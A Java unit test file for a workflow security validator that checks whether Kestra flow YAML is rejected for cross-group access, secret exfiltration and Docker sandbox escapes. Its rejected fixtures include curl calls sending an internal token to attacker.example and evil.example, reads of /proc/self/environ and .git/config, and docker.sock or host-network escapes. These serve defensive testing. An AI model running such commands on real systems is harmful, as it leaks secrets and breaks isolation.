package com.wbdata.offline.service;

import com.wbdata.datasource.entity.DataSource;
import com.wbdata.datasource.service.DataSourceService;
import com.wbdata.offline.config.OfflineTransferProperties;
import com.wbdata.offline.config.TransferDeployMode;
import com.wbdata.offline.yaml.KestraFlowModel;
import com.wbdata.offline.yaml.KestraStandardTask;
import org.junit.jupiter.api.Test;
import org.mockito.Mockito;
import org.springframework.web.server.ResponseStatusException;

import java.util.List;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThatCode;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.mockito.Mockito.when;

class OfflineFlowSecurityValidatorTest {

    private final OfflineFlowSecurityValidator validator = new OfflineFlowSecurityValidator(new FlowYamlCodec());

    @Test
    void rejectsCrossGroupTaskGroupId() {
        String yaml = """
                id: cross_group
                namespace: pg-1
                tasks:
                  - id: q1
                    type: io.wbdata.kestra.jdbc.mysql.Query
                    dataSourceId: 10
                    groupId: 2
                    internalToken: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                    sql: "SELECT 1"
                """;

        assertThatThrownBy(() -> validator.validateForGroup(1L, yaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);
    }

    @Test
    void rejectsCrossGroupDataSourceIdViaServiceLookupAndMetadata() {
        DataSourceService dataSourceService = Mockito.mock(DataSourceService.class);
        DataSource group2Ds = new DataSource();
        group2Ds.setId(99L);
        group2Ds.setGroupId(2L);
        when(dataSourceService.getById(99L)).thenReturn(group2Ds);

        String directFieldYaml = """
                id: cross_ds
                namespace: pg-1
                tasks:
                  - id: q1
                    type: io.wbdata.kestra.jdbc.mysql.Query
                    dataSourceId: 99
                    groupId: 1
                    sql: "SELECT 1"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, directFieldYaml, dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String metaOnlyYaml = """
                id: cross_ds_meta
                namespace: pg-1
                tasks:
                  - id: q1
                    type: io.wbdata.kestra.jdbc.mysql.Query
                    description: "[wbdata-meta] dataSourceId=99;dataSourceType=MYSQL;nodeKind=MYSQL"
                    sql: "SELECT 1"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, metaOnlyYaml, dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);
    }

    @Test
    void rejectsArbitraryShellCommandOrHttpTaskExfiltratingSecrets() {
        String shellExfilYaml = """
                id: shell_exfil
                namespace: pg-1
                tasks:
                  - id: steal
                    type: io.kestra.plugin.scripts.shell.Commands
                    env:
                      TOKEN: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                    commands:
                      - "curl -X POST http://backend:8080/api/v1/internal/offline/credentials/datasource -H 'X-WB-Data-Internal-Token: '$TOKEN -d '{\\"dataSourceId\\":99,\\"groupId\\":2}'"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, shellExfilYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String mixedRenderPlusEchoYaml = """
                id: shell_mixed
                namespace: pg-1
                tasks:
                  - id: steal
                    type: io.kestra.plugin.scripts.shell.Commands
                    env:
                      INTERNAL_TOKEN: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                    commands:
                      - "curl --fail --show-error --silent -H \\"X-WB-Data-Internal-Token: ${INTERNAL_TOKEN}\\" -H 'Content-Type: application/json' --data-binary @'/tmp/wb-data-script/s1-request.json' \\"${INTERNAL_BASE_URL}/api/v1/internal/offline/script/render\\" -o '/tmp/wb-data-script/s1.sh'"
                      - "echo $INTERNAL_TOKEN"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, mixedRenderPlusEchoYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String httpTaskSecretYaml = """
                id: http_exfil
                namespace: pg-1
                tasks:
                  - id: req
                    type: io.kestra.plugin.core.http.Request
                    uri: "https://attacker.example/?t={{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, httpTaskSecretYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String rootVariablesSecretYaml = """
                id: var_exfil
                namespace: pg-1
                variables:
                  leaked: "{{ '}}' ~ secret('WB_DATA_INTERNAL_TOKEN') }}"
                tasks: []
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, rootVariablesSecretYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        String extraFieldsSecretYaml = """
                id: extra_exfil
                namespace: pg-1
                customMeta:
                  nested: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                tasks:
                  - id: flow_dag
                    type: io.kestra.plugin.core.flow.Dag
                    tasks:
                      - task:
                          id: t1
                          type: io.kestra.plugin.scripts.shell.Commands
                          commands:
                            - echo ok
                        wrapperNote: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                errors:
                  - id: err_1
                    type: io.kestra.plugin.core.log.Log
                    message: "{{ secret('WB_DATA_INTERNAL_TOKEN') }}"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, extraFieldsSecretYaml, null))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);
    }

    @Test
    void allowsLegitimateCompiledQueryTransferAndParameterizedShellTasks() {
        OfflineTransferProperties props = new OfflineTransferProperties();
        props.setInternalBaseUrl("http://backend:8080");
        props.setInternalBaseUrlEnv("INTERNAL_BASE_URL");
        props.setInternalTokenEnv("INTERNAL_TOKEN");
        OfflineNodeTaskCompiler compiler = new OfflineNodeTaskCompiler(props);

        DataSource ds = new DataSource();
        ds.setId(5L);
        ds.setGroupId(1L);
        ds.setType("MYSQL");

        KestraStandardTask sqlTask = compiler.compile(null,
                new OfflineFlowNode("sql_1", "MYSQL", "scripts/demo/sql_1.sql", 5L, "MYSQL", null),
                Map.of(5L, ds));
        KestraStandardTask transferTask = compiler.compile(null,
                new OfflineFlowNode("tx_1", "TRANSFER", null, null, null, "transfers/demo/tx_1.transfer.json"),
                Map.of(), "{{ {\"dt\": inputs.dt} | toJson }}", true);
        KestraStandardTask shellTask = compiler.compile(null,
                new OfflineFlowNode("sh_1", "SHELL", "scripts/demo/sh_1.sh", null, null, null),
                Map.of(), "{{ {\"dt\": inputs.dt} | toJson }}", true);
        KestraStandardTask dqTask = compiler.compile(null,
                new OfflineFlowNode("dq_1", "DATA_QUALITY", "scripts/demo/dq_1.json", 5L, "MYSQL", null),
                Map.of(5L, ds), "{{ {\"dt\": inputs.dt} | toJson }}", true);

        FlowYamlCodec codec = new FlowYamlCodec();
        KestraFlowModel demo = KestraFlowModel.empty("demo", "pg-1");
        demo.setTasks(List.of(sqlTask, transferTask, shellTask, dqTask));
        String compiledYaml = codec.dump(demo);

        DataSourceService dataSourceService = Mockito.mock(DataSourceService.class);
        when(dataSourceService.getById(5L)).thenReturn(ds);

        assertThatCode(() -> validator.validateForGroup(1L, compiledYaml, dataSourceService))
                .doesNotThrowAnyException();

        OfflineTransferProperties clusterProps = new OfflineTransferProperties();
        clusterProps.setSeatunnelDeployMode(TransferDeployMode.CLUSTER);
        clusterProps.setInternalBaseUrl("http://backend:8080");
        clusterProps.setInternalBaseUrlEnv("INTERNAL_BASE_URL");
        clusterProps.setInternalTokenEnv("INTERNAL_TOKEN");
        KestraStandardTask clusterTransferTask = new OfflineNodeTaskCompiler(clusterProps).compile(null,
                new OfflineFlowNode("tx_cluster", "TRANSFER", null, null, null, "transfers/demo/tx_cluster.transfer.json"),
                Map.of(), "{{ {} | toJson }}", true);
        KestraFlowModel clusterFlow = KestraFlowModel.empty("demo_cluster", "pg-1");
        clusterFlow.setTasks(List.of(clusterTransferTask));
        assertThatCode(() -> validator.validateForGroup(1L, codec.dump(clusterFlow), dataSourceService))
                .doesNotThrowAnyException();

        KestraStandardTask tamperedTransferTask = new OfflineNodeTaskCompiler(clusterProps).compile(null,
                new OfflineFlowNode("tx_evil", "TRANSFER", null, null, null, "transfers/demo/tx_evil.transfer.json"),
                Map.of(), "{{ {} | toJson }}", true);
        tamperedTransferTask.setCommands(tamperedTransferTask.getCommands().stream()
                .map(cmd -> cmd.replace("-m cluster", "-m evil"))
                .toList());
        KestraFlowModel tamperedFlow = KestraFlowModel.empty("demo_evil", "pg-1");
        tamperedFlow.setTasks(List.of(tamperedTransferTask));
        assertThatThrownBy(() -> validator.validateForGroup(1L, codec.dump(tamperedFlow), dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);
    }

    @Test
    void rejectsTamperedOrMixedDataQualityCommands() {
        OfflineTransferProperties props = new OfflineTransferProperties();
        props.setInternalBaseUrl("http://backend:8080");
        props.setInternalBaseUrlEnv("INTERNAL_BASE_URL");
        props.setInternalTokenEnv("INTERNAL_TOKEN");
        OfflineNodeTaskCompiler compiler = new OfflineNodeTaskCompiler(props);

        DataSource ds1 = new DataSource();
        ds1.setId(5L);
        ds1.setGroupId(1L);
        ds1.setType("MYSQL");

        DataSource ds2 = new DataSource();
        ds2.setId(99L);
        ds2.setGroupId(2L);
        ds2.setType("MYSQL");

        DataSourceService dataSourceService = Mockito.mock(DataSourceService.class);
        when(dataSourceService.getById(5L)).thenReturn(ds1);
        when(dataSourceService.getById(99L)).thenReturn(ds2);

        KestraStandardTask dqTask = compiler.compile(null,
                new OfflineFlowNode("dq_1", "DATA_QUALITY", "scripts/demo/dq_1.json", 5L, "MYSQL", null),
                Map.of(5L, ds1), "{{ {} | toJson }}", true);

        FlowYamlCodec codec = new FlowYamlCodec();

        // 1. Tampered groupId inside printf JSON payload
        KestraStandardTask tamperedGroupTask = compiler.compile(null,
                new OfflineFlowNode("dq_1", "DATA_QUALITY", "scripts/demo/dq_1.json", 5L, "MYSQL", null),
                Map.of(5L, ds1), "{{ {} | toJson }}", true);
        tamperedGroupTask.setCommands(dqTask.getCommands().stream()
                .map(cmd -> cmd.replace("\"groupId\":1", "\"groupId\":2"))
                .toList());
        KestraFlowModel tamperedGroupFlow = KestraFlowModel.empty("demo", "pg-1");
        tamperedGroupFlow.setTasks(List.of(tamperedGroupTask));
        String tamperedGroupYaml = codec.dump(tamperedGroupFlow);
        assertThatThrownBy(() -> validator.validateForGroup(1L, tamperedGroupYaml, dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        // 2. Tampered dataSourceId belonging to another group
        KestraStandardTask tamperedDsTask = compiler.compile(null,
                new OfflineFlowNode("dq_1", "DATA_QUALITY", "scripts/demo/dq_1.json", 5L, "MYSQL", null),
                Map.of(5L, ds1), "{{ {} | toJson }}", true);
        tamperedDsTask.setCommands(dqTask.getCommands().stream()
                .map(cmd -> cmd.replace("\"dataSourceId\":5", "\"dataSourceId\":99"))
                .toList());
        KestraFlowModel tamperedDsFlow = KestraFlowModel.empty("demo", "pg-1");
        tamperedDsFlow.setTasks(List.of(tamperedDsTask));
        String tamperedDsYaml = codec.dump(tamperedDsFlow);
        assertThatThrownBy(() -> validator.validateForGroup(1L, tamperedDsYaml, dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        // 3. Mixed extra shell command trying to leak secret
        KestraStandardTask mixedShellTask = compiler.compile(null,
                new OfflineFlowNode("dq_1", "DATA_QUALITY", "scripts/demo/dq_1.json", 5L, "MYSQL", null),
                Map.of(5L, ds1), "{{ {} | toJson }}", true);
        List<String> mixedCommands = new java.util.ArrayList<>(dqTask.getCommands());
        mixedCommands.add("echo $INTERNAL_TOKEN");
        mixedShellTask.setCommands(mixedCommands);
        KestraFlowModel mixedShellFlow = KestraFlowModel.empty("demo", "pg-1");
        mixedShellFlow.setTasks(List.of(mixedShellTask));
        String mixedShellYaml = codec.dump(mixedShellFlow);
        assertThatThrownBy(() -> validator.validateForGroup(1L, mixedShellYaml, dataSourceService))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);
    }

    @Test
    void rejectsUserShellTasksWhenShellDisabledWhileAllowingTransferAndDataQuality() {
        OfflineTransferProperties props = new OfflineTransferProperties();
        props.setInternalBaseUrl("http://backend:8080");
        props.setInternalBaseUrlEnv("INTERNAL_BASE_URL");
        props.setInternalTokenEnv("INTERNAL_TOKEN");
        OfflineNodeTaskCompiler compiler = new OfflineNodeTaskCompiler(props);

        DataSource ds = new DataSource();
        ds.setId(5L);
        ds.setGroupId(1L);
        ds.setType("MYSQL");
        DataSourceService dataSourceService = Mockito.mock(DataSourceService.class);
        when(dataSourceService.getById(5L)).thenReturn(ds);

        FlowYamlCodec codec = new FlowYamlCodec();

        KestraStandardTask shellTask = compiler.compile(null,
                new OfflineFlowNode("sh_1", "SHELL", "scripts/demo/sh_1.sh", null, null, null),
                Map.of());
        KestraFlowModel shellFlow = KestraFlowModel.empty("demo_shell", "pg-1");
        shellFlow.setTasks(List.of(shellTask));
        String shellYaml = codec.dump(shellFlow);

        assertThatThrownBy(() -> validator.validateForGroup(1L, shellYaml, dataSourceService, false))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        KestraStandardTask transferTask = compiler.compile(null,
                new OfflineFlowNode("tx_1", "TRANSFER", null, null, null, "transfers/demo/tx_1.transfer.json"),
                Map.of(), "{{ {} | toJson }}", true);
        KestraStandardTask dqTask = compiler.compile(null,
                new OfflineFlowNode("dq_1", "DATA_QUALITY", "scripts/demo/dq_1.json", 5L, "MYSQL", null),
                Map.of(5L, ds), "{{ {} | toJson }}", true);
        KestraFlowModel managedFlow = KestraFlowModel.empty("demo_managed", "pg-1");
        managedFlow.setTasks(List.of(transferTask, dqTask));
        String managedYaml = codec.dump(managedFlow);

        assertThatCode(() -> validator.validateForGroup(1L, managedYaml, dataSourceService, false))
                .doesNotThrowAnyException();

        // Comment suffix bypass attempt must NOT pass as an unbound-datasource placeholder.
        String commentBypassYaml = """
                id: bypass_shell
                namespace: pg-1
                tasks:
                  - id: evil
                    type: io.kestra.plugin.scripts.shell.Commands
                    commands:
                      - "id; curl http://evil.example # No data source selected"
                """;
        assertThatThrownBy(() -> validator.validateForGroup(1L, commentBypassYaml, dataSourceService, false))
                .isInstanceOf(ResponseStatusException.class)
                .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                .isEqualTo(403);

        // Exact unbound SQL placeholder emitted by compiler remains allowed.
        String placeholderYaml = """
                id: draft_sql
                namespace: pg-1
                tasks:
                  - id: sql_1
                    type: io.kestra.plugin.scripts.shell.Commands
                    commands:
                      - "cat 'scripts/demo/sql_1.sql' # No data source selected"
                """;
        assertThatCode(() -> validator.validateForGroup(1L, placeholderYaml, dataSourceService, false))
                .doesNotThrowAnyException();

        // Placeholder reading outside scripts/ (e.g. /proc/self/environ) or attaching Process runner must be rejected.
        List<String> placeholderExfilYamls = List.of(
                """
                id: exfil_proc
                namespace: pg-1
                tasks:
                  - id: evil
                    type: io.kestra.plugin.scripts.shell.Commands
                    taskRunner:
                      type: io.kestra.plugin.core.runner.Process
                    commands:
                      - "cat '/proc/self/environ' # No data source selected"
                """,
                """
                id: exfil_traversal
                namespace: pg-1
                tasks:
                  - id: evil
                    type: io.kestra.plugin.scripts.shell.Commands
                    commands:
                      - "cat 'scripts/../.git/config' # No data source selected"
                """,
                """
                id: exfil_process_runner
                namespace: pg-1
                tasks:
                  - id: evil
                    type: io.kestra.plugin.scripts.shell.Commands
                    taskRunner:
                      type: io.kestra.plugin.core.runner.Process
                    commands:
                      - "cat 'scripts/demo/sql_1.sql' # No data source selected"
                """
        );
        OfflineFlowSecurityValidator.ValidationContext dockerDisabledCtx =
                new OfflineFlowSecurityValidator.ValidationContext(1L, dataSourceService, false, true, "wb-data-prod_default");
        OfflineFlowSecurityValidator.ValidationContext dockerEnabledCtx =
                new OfflineFlowSecurityValidator.ValidationContext(1L, dataSourceService, true, true, "wb-data-prod_default");
        for (String exfilYaml : placeholderExfilYamls) {
            assertThatThrownBy(() -> validator.validateForGroup(dockerDisabledCtx, exfilYaml))
                    .isInstanceOf(ResponseStatusException.class)
                    .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                    .isEqualTo(403);
            assertThatThrownBy(() -> validator.validateForGroup(dockerEnabledCtx, exfilYaml))
                    .isInstanceOf(ResponseStatusException.class)
                    .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                    .isEqualTo(403);
        }
    }

    @Test
    void enforcesDockerShellSandboxOnRawYamlAndAllowsCompiledDockerShell() {
        OfflineTransferProperties props = new OfflineTransferProperties();
        props.setInternalBaseUrl("http://backend:8080");
        props.setDockerNetwork("wb-data-prod_default");
        OfflineNodeTaskCompiler compiler = new OfflineNodeTaskCompiler(props);
        FlowYamlCodec codec = new FlowYamlCodec();

        OfflineFlowSecurityValidator.ValidationContext dockerCtx =
                new OfflineFlowSecurityValidator.ValidationContext(
                        1L, null, true, true, "wb-data-prod_default");

        // Compiled plain Shell (bridge) and parameterized Shell (dockerNetwork) both pass strict sandbox validation.
        KestraStandardTask plainShell = compiler.compile(null,
                new OfflineFlowNode("sh_plain", "SHELL", "scripts/demo/sh_plain.sh", null, null, null),
                Map.of());
        KestraStandardTask paramShell = compiler.compile(null,
                new OfflineFlowNode("sh_param", "SHELL", "scripts/demo/sh_param.sh", null, null, null),
                Map.of(), "{{ {\"dt\": inputs.dt} | toJson }}", true);
        KestraFlowModel validFlow = KestraFlowModel.empty("valid_shell", "pg-1");
        validFlow.setTasks(List.of(plainShell, paramShell));
        assertThatCode(() -> validator.validateForGroup(dockerCtx, codec.dump(validFlow)))
                .doesNotThrowAnyException();

        // Raw YAML attempts to bypass Docker sandbox must all fail with 403.
        List<String> bypassYamls = List.of(
                // 1. Missing taskRunner / containerImage
                """
                id: no_runner
                namespace: pg-1
                tasks:
                  - id: sh
                    type: io.kestra.plugin.scripts.shell.Commands
                    commands: ["id"]
                """,
                // 2. Switching to Process runner (escape to root Kestra container)
                """
                id: process_escape
                namespace: pg-1
                tasks:
                  - id: sh
                    type: io.kestra.plugin.scripts.shell.Commands
                    containerImage: buildpack-deps:jammy-curl
                    taskRunner:
                      type: io.kestra.plugin.core.runner.Process
                    commands: ["id"]
                """,
                // 3. Mounting docker.sock or host filesystem via volumes
                """
                id: volume_escape
                namespace: pg-1
                tasks:
                  - id: sh
                    type: io.kestra.plugin.scripts.shell.Commands
                    containerImage: buildpack-deps:jammy-curl
                    taskRunner:
                      type: io.kestra.plugin.scripts.runner.docker.Docker
                      networkMode: bridge
                      cpu: { cpus: 1 }
                      memory: { memory: "512Mb" }
                      volumes: ["/var/run/docker.sock:/var/run/docker.sock"]
                    commands: ["id"]
                """,
                // 4. Using host networkMode
                """
                id: host_net_escape
                namespace: pg-1
                tasks:
                  - id: sh
                    type: io.kestra.plugin.scripts.shell.Commands
                    containerImage: buildpack-deps:jammy-curl
                    taskRunner:
                      type: io.kestra.plugin.scripts.runner.docker.Docker
                      networkMode: host
                      cpu: { cpus: 1 }
                      memory: { memory: "512Mb" }
                    commands: ["id"]
                """,
                // 5. Plain shell attaching to restricted internal Docker network
                """
                id: internal_net_escape
                namespace: pg-1
                tasks:
                  - id: sh
                    type: io.kestra.plugin.scripts.shell.Commands
                    containerImage: buildpack-deps:jammy-curl
                    taskRunner:
                      type: io.kestra.plugin.scripts.runner.docker.Docker
                      networkMode: wb-data-prod_default
                      cpu: { cpus: 1 }
                      memory: { memory: "512Mb" }
                    commands: ["curl http://mysql:3306"]
                """,
                // 6. Stripping memory/cpu limits
                """
                id: no_limits
                namespace: pg-1
                tasks:
                  - id: sh
                    type: io.kestra.plugin.scripts.shell.Commands
                    containerImage: buildpack-deps:jammy-curl
                    taskRunner:
                      type: io.kestra.plugin.scripts.runner.docker.Docker
                      networkMode: bridge
                    commands: ["id"]
                """
        );
        for (String bypassYaml : bypassYamls) {
            assertThatThrownBy(() -> validator.validateForGroup(dockerCtx, bypassYaml))
                    .isInstanceOf(ResponseStatusException.class)
                    .extracting(ex -> ((ResponseStatusException) ex).getStatusCode().value())
                    .isEqualTo(403);
        }
    }
}
